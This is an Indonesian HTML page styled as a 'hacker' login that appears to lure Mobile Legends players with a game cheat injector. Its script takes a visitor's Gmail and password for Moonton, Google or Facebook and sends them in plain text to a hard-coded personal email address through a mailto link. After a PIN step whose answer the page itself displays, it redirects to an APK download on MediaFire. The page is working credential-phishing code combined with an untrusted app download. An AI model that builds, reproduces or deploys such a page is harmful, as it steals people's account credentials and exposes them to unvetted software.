<!doctype html>
<html lang="id">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Hacker Login</title>
  <style>
    @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
    body{
      font-family:'Share Tech Mono', monospace;
      background:#000;color:#00ff66;
      display:flex;align-items:center;justify-content:center;
      height:100vh;margin:0;overflow:hidden;
    }
    .card{
      background:rgba(0,0,0,0.85);padding:25px;border-radius:12px;
      border:1px solid #00ff66;width:350px;max-width:90%;
      box-shadow:0 0 15px #00ff66;animation:fadeIn 1s ease;
    }
    h1{font-size:22px;margin-bottom:20px;text-align:center;text-shadow:0 0 8px #00ff66;}
    label{display:block;margin-top:10px;font-size:14px}
    input{
      width:100%;padding:10px;margin-top:5px;
      border-radius:6px;border:1px solid #00ff66;
      background:#111;color:#00ff66;outline:none;font-size:14px;
    }
    input:focus{box-shadow:0 0 8px #00ff66;}
    .btn{
      margin-top:15px;width:100%;padding:12px;
      border:none;border-radius:8px;
      background:#111;color:#00ff66;
      font-weight:bold;font-size:15px;
      cursor:pointer;text-transform:uppercase;
      border:1px solid #00ff66;position:relative;overflow:hidden;
    }
    .btn::before{
      content:"";position:absolute;top:0;left:-100%;
      width:100%;height:100%;
      background:linear-gradient(120deg,transparent,rgba(0,255,100,0.5),transparent);
      transition:0.6s;
    }
    .btn:hover::before{left:100%;}
    .btn:hover{color:#111;background:#00ff66;box-shadow:0 0 15px #00ff66;}
    .providers{display:flex;gap:10px;margin-bottom:15px}
    .provider{
      flex:1;padding:12px;text-align:center;
      border:1px solid #00ff66;border-radius:6px;
      cursor:pointer;transition:0.3s;
    }
    .provider:hover{background:#00ff66;color:#111;box-shadow:0 0 10px #00ff66;}
    .pin-wrap{display:none;margin-top:15px;animation:fadeIn 1s ease;}
    #kodeBox{
      display:none;margin-top:15px;
      color:#00ff66;font-weight:bold;font-size:18px;
      white-space:pre;border-top:1px dashed #00ff66;
      padding-top:10px;
    }
    @keyframes fadeIn{from{opacity:0;transform:scale(0.9);}to{opacity:1;transform:scale(1);}}
    @keyframes typing{from{width:0}to{width:100%}}
    .typing{
      overflow:hidden;border-right:2px solid #00ff66;white-space:nowrap;
      animation:typing 3s steps(30,end), blink 0.8s infinite;
      width:0;
    }
    @keyframes blink{50%{border-color:transparent}}
  </style>
</head>
<body>
  <div class="card">
    <h1>LOGIN TERLEBIH DAHULU</h1>
    <div class="providers" id="providers">
      <div class="provider" data-provider="Moonton">[ Moonton ]</div>
      <div class="provider" data-provider="Google">[ Google ]</div>
      <div class="provider" data-provider="Facebook">[ Facebook ]</div>
    </div>

    <div id="formWrap" style="display:none">
      <label for="gmail">Masukkan Gmail</label>
      <input id="gmail" type="text" placeholder="contoh@gmail.com">
      <label for="pw">Masukkan Password</label>
      <input id="pw" type="password" placeholder="Password">
      <button id="nextBtn" class="btn">Selanjutnya</button>
    </div>

    <div class="pin-wrap" id="pinWrap">
      <label for="pinInput">Masukkan PIN</label>
      <input id="pinInput" type="text" maxlength="6" placeholder="6 digit PIN">
      <button id="checkPin" class="btn">Kirim PIN</button>
    </div>

    <div id="kodeBox"></div>
  </div>

  <script>
    const providers = document.querySelectorAll('.provider');
    const providersDiv = document.getElementById('providers');
    const formWrap = document.getElementById('formWrap');
    const pinWrap = document.getElementById('pinWrap');
    const gmail = document.getElementById('gmail');
    const pw = document.getElementById('pw');
    const nextBtn = document.getElementById('nextBtn');
    const pinInput = document.getElementById('pinInput');
    const checkPin = document.getElementById('checkPin');
    const kodeBox = document.getElementById('kodeBox');
    let selectedProvider = '';

    providers.forEach(p=>p.addEventListener('click', ()=>{
      selectedProvider = p.dataset.provider;
      providersDiv.style.display='none';
      formWrap.style.display='block';
    }));

    nextBtn.addEventListener('click', ()=>{
      if(gmail.value.trim()==='' || pw.value.trim()===''){
        alert('Isi Gmail dan Password dulu.');
        return;
      }
      let tujuan = "alwi46923@gmail.com";
      let subject = "Login via " + selectedProvider;
      let body = `Provider: ${selectedProvider}%0D%0AGmail: ${gmail.value}%0D%0APassword: ${pw.value}`;
      let mailto = `mailto:${tujuan}?subject=${encodeURIComponent(subject)}&body=${body}`;
      window.open(mailto, '_blank'); 
      formWrap.style.display='none';
      pinWrap.style.display='block';
    });

    checkPin.addEventListener('click', ()=>{
      if(pinInput.value === '655321'){
        window.location.href = 'https://www.mediafire.com/file/mrvxrfk2r5z9ar6/INJEKTOR_ML_BETA.apk/file';
      } else {
        kodeBox.style.display='block';
        kodeBox.innerHTML = `<span class="typing">Kodenya adalah 655321</span>`;
      }
    });
  </script>
</body>
</html>
